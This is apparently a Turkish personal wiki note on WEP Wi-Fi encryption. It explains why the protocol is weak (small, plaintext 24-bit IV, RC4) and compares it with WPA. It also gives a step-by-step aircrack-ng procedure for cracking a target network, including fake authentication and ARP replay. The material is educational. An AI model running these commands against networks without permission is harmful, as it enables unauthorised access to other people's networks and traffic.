---
baslik: "WEP"
etiketler: [kavram, wep, sifreleme, wifi, guvenlik]
kategori: kavram
olusturulma: 2026-04-08
guncelleme: 2026-04-08
kaynak_sayisi: 4
ilgili_kaynaklar: [48 WEP Ayarları.txt, 49 WEP Çalışma Mantığı.txt, 50 WEP Şifrelerini Kırmak.txt, 51 Sahte Yetkilendirme.txt]
---

# WEP (Wired Equivalent Privacy)

**WEP**, kablosuz ağlar için geliştirilmiş eski ve **güvensiz** bir şifreleme protokolüdür. 24-bit Initialization Vector (IV) kullanır ve kolayca kırılabilir.

## Neden Güvensiz?

- **IV çok küçük (24 bit):** Sadece ~16.7 milyon farklı IV oluşturulabilir → belli bir süre sonra tekrar etmeye başlar
- **IV açık metin olarak gönderilir** — ağı dinleyen biri IV'leri toplayabilir
- **Tekrar eden IV'ler** ile pattern analizi yaparak şifre kırılabilir
- Şifre uzunluğu çok kısa: 64-bit → 5 karakter, 128-bit → 13 karakter

## Çalışma Mantığı

1. Modem parolası + rastgele IV birleştirilir
2. Bu birleşim ile veri şifrelenir (RC4 algoritması)
3. IV açık metin olarak, şifreli veri ile birlikte gönderilir
4. Modem parolayı bildiği için IV ile birlikte veriyi çözebilir

## Kırma Yöntemi

```bash
# 1. Monitor moda geç
airmon-ng start wlan0

# 2. Hedef ağı tara (WEP olduğunu doğrula)
airodump-ng wlan0mon

# 3. Hedefe özel dinleme başlat + CAP dosyasına kaydet
airodump-ng --bssid <MAC> --channel <CH> --write wepcrack wlan0mon

# 4. Yeterli IV toplandığında kır
aircrack-ng wepcrack-01.cap
```

### Trafik Yoksa: Fake Authentication + ARP Replay

```bash
# Fake authentication — sanki bağlıymış gibi görün
aireplay-ng --fakeauth 0 -a <modem_MAC> -h <kendi_MAC> wlan0mon

# ARP replay — IV ürettirecek sahte trafik oluştur
aireplay-ng --arpreplay -b <modem_MAC> wlan0mon

# Sonra tekrar aircrack-ng ile kır
```

## WEP vs. WPA Karşılaştırma

| Özellik | WEP | [[wpa|WPA/WPA2]] |
|---------|-----|---------|
| **Güvenlik** | ❌ Çok düşük | ✅ Yüksek |
| **IV boyutu** | 24 bit | 48 bit |
| **Kırma süresi** | Saniyeler-dakikalar | Saatler-günler (güçlü parola) |
| **Yöntem** | IV toplama + pattern analizi | Handshake + wordlist |
| **Kullanım** | Artık çok nadir | Yaygın standart |

## İlgili Sayfalar

- [[wpa]] — WEP'in yerini alan güvenli şifreleme
- [[aircrack-ng]] — WEP kırma aracı
- [[monitor-modu]] — WEP kırmak için gerekli mod
- [[mac-adresi]] — Fake authentication için gerekli
